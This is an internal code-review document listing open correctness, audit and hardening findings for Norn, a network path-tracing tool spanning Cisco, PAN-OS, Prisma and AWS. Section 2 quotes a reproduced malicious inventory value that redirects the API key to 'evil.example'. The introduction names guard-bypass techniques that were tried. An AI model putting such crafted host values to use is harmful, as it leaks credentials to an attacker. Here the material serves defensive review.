# Engine review: open findings (2026-12-04)

The 2026-12-04 review covered every engine: the trace engine, Cisco IOS-XE, PAN-OS/Panorama, Prisma Access, AWS, the
read-only guards and transports, and topology discovery. Each finding was checked against the code, and most were
reproduced. The worst ones (confident verdicts on a guess) were fixed in `9f362cd` and are recorded in D24 in
`docs/decisions.md`. This file lists what is still open.

Nothing here lets Norn change device state or bypass a guard. Bypass attempts were tried and refused: newline smuggling,
abbreviations, Unicode look-alikes, XML injection, AWS resource/paginator paths. These findings are about answers that
are wrong or over-confident in edge cases, gaps in the audit trail, and robustness.

How to read an entry:
- **Status:** *reproduced* means shown with a script or test; *from code* means clear from reading but not run; *verify on
  a device* means it depends on real output Norn has never seen.
- **Effect:** what the user would see.
- **Fix:** the suggested change.
- **Effort:** S is about an hour with tests, M about half a day, L more.
- Locations name the function; line numbers drift.

## 1. Wrong or over-confident verdicts

These break the spirit of hard rule 3 (never guess) in edge cases. Fix them first.

### 1.1 Cisco: CEF "no route" is parsed as a discard route
- **Where:** `drivers/cisco_iosxe.py` `_DROP_RE` (contains `no route`), `parse_cef`, and the `first.kind == "drop"` branch of `step`.
- **Status:** from code; the real output form needs verifying on a device (V8).
- **Problem:** IOS-XE answers `show ip cef <ip>` for an unroutable address with `0.0.0.0/0` followed by `no route`. That
  becomes a `drop` entry, so the hop says "drops traffic (Null0/discard)".
- **Effect:** the D17 "why is there no route" evidence (BGP table, static routes) never runs on real output. Neither does
  its rule that a usable route in that evidence makes the hop UNKNOWN. `tests/test_route_diag.py` stubs `entries=[]`,
  so it never exercises this path.
- **Fix:** have `parse_cef` return no entries for `no route`. Keep `drop` for Null0/discard. Add a fixture in the real
  output form.
- **Effort:** S.

### 1.2 Cisco: NAT / zone firewall / inspect detection misses cases
- **Where:** `drivers/cisco_iosxe.py` `step` (`unevaluated_features` runs last) and `unevaluated_features` (`name.lower()`).
- **Status:** reproduced with a stubbed client.
- **Problem (a):** "no route", discard and outbound-ACL-deny BLOCKs return before the feature check.
  - IOS translates outside-to-inside before routing, so with NAT on the ingress interface "no route to <public IP>" can
    be wrong.
  - IOS translates inside-to-outside before the outbound ACL, so that ACL sees the translated source.
  - An inbound-ACL deny is still a real deny.
- **Problem (b):** interface names are compared as typed. An inventory link with `Gi0/0/0` never matches
  `GigabitEthernet0/0/0` from `show ip nat statistics`, so NAT on that interface is silently missed.
- **Fix:**
  - Run the feature check before any BLOCK that NAT could change, and make that BLOCK UNKNOWN when NAT is present.
  - Compare names with `discovery.model.normalise_interface` on both sides.
- **Effort:** M.

### 1.3 Cisco: an `Incomplete` ARP entry counts as resolved
- **Where:** `drivers/cisco_iosxe.py` `step`, the `if arp:` branch.
- **Status:** reproduced.
- **Problem:** a row whose MAC is `Incomplete` (ARP failed, the host is not answering) is truthy.
- **Effect:** the hop says "ARP x -> Incomplete" and stays PASS.
- **Fix:** treat a MAC that is not a dotted hex address as "no usable ARP entry". That gives WARN, the same as no entry.
- **Effort:** S.

### 1.4 Cisco: a permit below an uncertain deny is only WARN
- **Where:** `drivers/cisco_iosxe.py` `step`, the uncertain-ACL handling.
- **Status:** reproduced.
- **Problem:** `deny ... dscp af11` or an object-group deny that might match, followed by `permit ip any any`, gives
  WARN, and the trace can end REACHABLE (exit 0). Prisma treats the same case as UNKNOWN (hard rule 3).
- **Note:** G11 documents the WARN for object-groups, so this is a design choice to revisit, not an oversight.
- **Fix:** make the hop UNKNOWN when any uncertain entry above the matching permit is a `deny`.
- **Effort:** S.

### 1.5 AWS: the peer-ENI lookup runs on every security-group check
- **Where:** `drivers/aws.py` `AwsWalker._peer_eni` and its callers in `_walk`, `_deliver_local` and the NLB/PrivateLink paths.
- **Status:** from code.
- **Problem:** to resolve SG-reference rules, Norn looks up the ENI owning the other address with no VPC filter, even
  when no rule references a group. With overlapping CIDRs in one region (common, and the usual reason for private NAT)
  `find_eni` raises `AmbiguousEni`.
- **Effect:** the whole AWS step becomes UNKNOWN.
- **Fix:** look the peer up only when an evaluated group has `UserIdGroupPairs`, narrowed by the VPC the path is in. If
  it is still ambiguous, mark only the reference rules uncertain.
- **Effort:** S.

### 1.6 AWS: missing objects and states pass silently
- **Where:** `drivers/aws.py` `_cross`, TGW and VPC attachment handling, `_via_endpoint`, `_via_tgw_peering`, `_deliver_local`.
- **Status:** from code.
- **Problems:**
  - When `nacl()` returns nothing, the NACL check is skipped (`continue`). Every subnet has a NACL, so "none returned"
    means it could not be read. Shared-VPC participants may not see the owner's NACLs.
  - These states are never checked: the TGW ingress attachment, the destination VPC attachment, the GWLB endpoint,
    TGW peering, and a detached ENI (`available`, no Attachment), which is still "delivered".
- **Fix:** a missing NACL and any object not in a good state are UNKNOWN, naming the object.
- **Effort:** M.

### 1.7 AWS: route choice in edge cases
- **Where:** `drivers/aws.py` `lookup_route`, `search_tgw_routes`, `_tgw_*`, `_subnet_in_az`.
- **Status:** reproduced (tie-break); from code (the rest).
- **Problems:**
  - **Equal-length routes:** the first in the list wins. AWS prefers local, then static, then propagated. Rank ties by
    `Origin`, and WARN if that does not separate them.
  - **TGW routes that name a prefix list:** they are taken without checking that the address is in the list, at
    prefix length 0. Expand them with `prefix_list()` and use the real length.
  - **TGW to VPC subnet:** when the AZ is unknown (a trace starting at a TGW attachment or VGW) the first attachment
    subnet is used silently. With appliance mode AWS picks the AZ by flow hash. Make both WARN and list the
    alternatives.
  - **TGW ECMP** across attachments stays INFO. Hard rule 3 says ECMP is WARN with alternatives (G14 documents
    first-path only).
- **Effort:** M.

### 1.8 PAN-OS: an inferred ingress is a clean PASS
- **Where:** `drivers/panos.py` `step` (`ingress ... inferred from route back`).
- **Status:** reproduced.
- **Problem:** with no arrival interface, the ingress and from-zone come from a route lookup back to the source. With
  asymmetric routing the real zone differs. Cisco makes the same case WARN with a warning; PAN-OS adds only a detail
  line.
- **Fix:** WARN plus a `warnings` entry.
- **Effort:** S.

### 1.9 PAN-OS: NAT match without the egress interface; PBF and ECMP not modelled
- **Where:** `drivers/panos.py` `PanosClient.nat_match` (reuses `_match_fields`) and `step`.
- **Status:** from code; verify on a device.
- **Problems:**
  - `test nat-policy-match` is sent without `to-interface`. NAT rules that name a destination interface (common for
    outbound SNAT) may not match. The result would be a confident "no NAT" and an untranslated onward flow.
  - Policy-based forwarding runs before the route lookup and can change the egress interface and zone.
  - A single `fib-lookup` answer is taken with no ECMP check.
  - None of these is in `gaps-and-roadmap.md`.
- **Fix:** pass `to-interface=<fib egress>`, and check on a real firewall that this changes the match. Add PBF/ECMP to
  the gaps list (or detect PBF rules and WARN).
- **Effort:** S (`to-interface`); M (PBF detection).

### 1.10 Prisma: default rules are assumed to be stock
- **Where:** `drivers/prisma.py` `step`, the no-match and action handling.
- **Status:** from code.
- **Problems:**
  - Norn hard-codes intrazone-default allow (WARN) and interzone-default deny (BLOCK). SCM lets admins override both,
    and overriding intrazone to deny is common hardening.
  - A matched rule whose `action` is missing or unrecognised becomes BLOCK.
- **Fix:**
  - Say in the hop that the default action is assumed, and read the override if SCM exposes it.
  - A missing or unknown action is UNKNOWN; only deny/drop/reset-* is BLOCK. PAN-OS already does this.
- **Effort:** S.

### 1.11 Engine and symmetry
- **Status:** reproduced (stateful exemption); from code (the rest).
- **Stateful-reply exemption is too wide** (`symmetry.stateful_reply_enis`): it takes every SG egress PASS before the
  first route lookup, so a firewall appliance ENI can qualify, not only the source ENI. With SNAT on the appliance the
  reply at that ENI is not the exact reverse of the request. Fix: accept the egress hop only when it belongs to the
  source ENI (S).
- **Symmetry ignores ECMP:** it compares one arbitrary ECMP member per direction and can say SYMMETRIC. Fix: an ECMP
  (or PBR, or inferred-ingress) WARN in either direction adds an "unclear" item (S).
- **Loops are a confident BLOCKED** even when a WARN hop (PBR, ECMP) on the loop means Norn's view of forwarding may be
  wrong. Fix: INCOMPLETE when any hop on the loop is WARN (S).
- **`Flow` validates only the addresses:** `protocol="foo"` fails later, and ports such as -1 or 70000 are accepted from
  the web API and library callers. Fix: validate in `__post_init__` (S).
- **Non-Norn exception text** (`engine._failure`) is put in the hop summary; a requests or netmiko message can carry a
  URL or host. No credential path was found, but scrub URLs anyway (S).

## 2. Audit trail and safety layer

- **Done (2026-12-09): AssumeRole is audited**, and a lock in `AwsEnv` means a role is assumed once even from
  `find_eni`'s thread pool. Was: AssumeRole is never audited (`drivers/aws.py` `AwsEnv.session`).
  - The STS call runs outside `AwsEnv.call`, and the botocore hook logs only refusals. It is the one call that mints
    credentials.
  - Fix: log role ARN, session name, whether an external ID was used (never its value) and ok/error. Also add a lock
    around `session()`/`client()`: `find_eni`'s thread pool can assume the same role twice. S.
- **An unwritable audit log is silent** (`audit.log` swallows every error by design).
  - A bad `NORN_AUDIT_LOG` path or a symlinked directory leaves no audit trail, and nobody is told.
  - Fix: a preflight write at CLI/web start-up that warns loudly, or refuses unless an opt-out variable is set. S.
- **Audit records are written after the send, one per logical request.**
  - A kill mid-request leaves no record, and retries (PAN-OS 2 URLs x 2 attempts, SCM, botocore) are one record.
  - Netmiko login prep is logged only if login succeeds.
  - The SCM token POST is logged "ok" before it is sent.
  - Fix: log each send attempt with its real status. M.
- **Inventory hosts and ports are not validated** (`inventory.py` device and Panorama loaders; `XmlApi.__init__` builds
  the URL).
  - Reproduced: `host: a@evil.example:9/x?` with `port: "443x"` sends the API key to evil.example.
  - Fix: hostname/IP pattern only (no `@ / ? # \`, whitespace or control characters) and integer ports 1-65535,
    including `peer_host`. S.
- **PAN-OS request details:**
  - `check_panos_request` checks `cmd.lstrip()` but sends `cmd` unchanged (leading non-breaking spaces pass).
  - Trailing comments and processing instructions are accepted.
  - `vsys` has no format check.
  - The config xpath allowlist admits any subtree, including `shared/local-user-database`, whose answer would land in
    evidence.
  - Fix: reject `cmd != cmd.strip()`, comments and PIs; `vsys` must match `[A-Za-z0-9_-]{1,32}`; allow only the
    subtrees the drivers read (rulebase, address, service, zone, routing-table). S.
- **Audit directory hardening:**
  - A symlinked ancestor of the log directory is followed.
  - An existing directory with loose permissions is not tightened.
  - Low; S.

## 3. Topology discovery

- **A tunnel the last crawl saw down is still followed** (`discovery/view.py` `_learned_lookup`,
  `found_status_and_details`).
  - The hop is WARN and the trace can end REACHABLE over a broken tunnel. The view docstring calls this intended; it
    conflicts with "live data first".
  - Fix: down (and IPsec unknown) is UNKNOWN + INCOMPLETE, like other half-known links. S.
- **`ends_agree` accepts disjoint AWS ends** (`discovery/links.py`).
  - A declared `vgw-X` end and a crawled `tgw-attach-Y` end "agree" because their keys do not overlap, so a wrong
    declared link shows as confirmed. Reproduced.
  - Fix: AWS ends must share and match their primary id. S.
- **Two tunnel pairs on one IP pair create false learned links** (`discovery/join.py`).
  - Example: GRE plus VTI between the same endpoints produces cross links (`Tunnel1<->Tunnel2`) with no conflicts.
    Reproduced.
  - Fix: more than one mate means inferred with conflicts, or join on a further discriminator. M.
- **A future `last_confirmed` never expires** (`discovery/links.py` `_time`, `view.py` age).
  - A clock jump back makes a link fresh forever.
  - Fix: reject or expire timestamps beyond now plus a small skew. S.
- **Two crawls at once lose updates** (`crawl.py` `run`, `store.py` `save`).
  - The lock covers only the write.
  - Fix: hold a non-blocking crawl lock for the whole run, or reload and re-merge under the lock. S.
- **A large store can be saved but not loaded** (`store.py`).
  - Indented JSON passes the 5 MiB load cap at about 3,000-3,500 links, below `MAX_LINKS`. The next load ignores the
    whole file with a warning.
  - Fix: check size and count when saving and drop `indent`. S.
- **The SCM tunnel parser can answer "nothing"** (`discovery/observe/scm.py`).
  - A missing tunnel/gateway, an FQDN peer, or a same-named object in the other folder yields no tunnel. The
    previously learned links are then marked absent.
  - Fix: raise `DeviceError` when a referenced object is missing, and key by (folder, name). V23 is still unverified. S.
- **`--dry-run` under-reports** (`discovery/plan.py`): it omits Panorama `show devices all`, and ignores `max_devices`,
  cooldowns and conditional commands. Build it from the crawler's own selection. S.
- **The store is not checked for authenticity** (`store.py` `load`).
  - A group- or world-writable `topology.json` is accepted, and learned links steer next hops.
  - Fix: refuse a file not owned by the user or with mode beyond 0600; recompute `id` on load; open the `.lock` file
    with `O_NOFOLLOW`. S.
- **Smaller points:**
  - GRE tunnels count as up from interface state alone.
  - A passive HA member is queried directly when Panorama's device list failed.
  - The crawler's deadline starts at construction.
  - An empty `topology:` value disables learned links for traces but not for crawls.

## 4. Robustness and cleanup

- **Cisco ACL parsing:** one unusual line (`remark` if the device prints it, numeric ICMP type, `dscp`, `ttl`,
  `dynamic`, `evaluate`) fails the whole ACL as a template error. The hop is UNKNOWN: honest, but useless for ACLs with
  remarks. Filter remarks, and parse the remaining entries one by one, marking the odd ones uncertain. M.
- **Cisco:** `% Network not in table` from `show ip cef` reads as "could not parse" (UNKNOWN). It is the safe
  direction, but it should be "no route" with the diagnosis. S.
- **PAN-OS:** the static-route evidence parser iterates every `entry`, including path-monitor destinations. Evidence
  text only. S.
- **Prisma:**
  - Objects are keyed by name only, so duplicates across folders are last-wins.
  - Empty required lists (`from: []`) are handled differently per field.
  - Application dependencies are not modelled (G6).
  - A 401 mid-trace does not clear the cached token.
  - S each.
- **AWS:**
  - The NAT gateway uses `NatGatewayAddresses[0]` instead of the `IsPrimary` entry.
  - `AdditionalRoutesAvailable` is ignored on TGW route searches.
  - A tcp/udp flow without a port matches only all-port rules, and the message reads like a block.
  - S each.
- **`netutil`:** `port_in_spec` and `ip_in` have no callers left. `port_in_spec` returns False for unparseable specs
  and `ip_in` skips invalid prefixes, which makes them traps for new code. Remove them. S.

## 5. Enhancements suggested by the review

- **Transit Gateway SG referencing:** read `Options.SecurityGroupReferencingSupport` on the TGW and its VPC attachments.
  References across a TGW could then be confirmed instead of always UNKNOWN. This needs no new IAM action:
  `DescribeTransitGateways` and `DescribeTransitGatewayVpcAttachments` are already allowed. M.
- **Real-device fixtures (R3):** items 1.1, 1.9 and the ACL remark question in section 4 depend on output Norn has never
  seen. One captured `show ip cef` (no route), `show ip access-lists` (with remarks) and `test nat-policy-match` (rule
  with a destination interface) would settle them.

## Suggested order

1. Quick verdict fixes, all S: 1.3, 1.4, 1.5, 1.8, 1.10, and the engine items in 1.11.
2. Audit and input hardening, mostly S: section 2, especially the AssumeRole audit and inventory host validation.
3. Cisco correctness, needs device output: 1.1 and 1.2, together with a fixture capture.
4. Discovery: down tunnels, `ends_agree`, the future-timestamp check, then the store and concurrency items.
5. AWS edge cases (1.6, 1.7) and the section 4 cleanups.
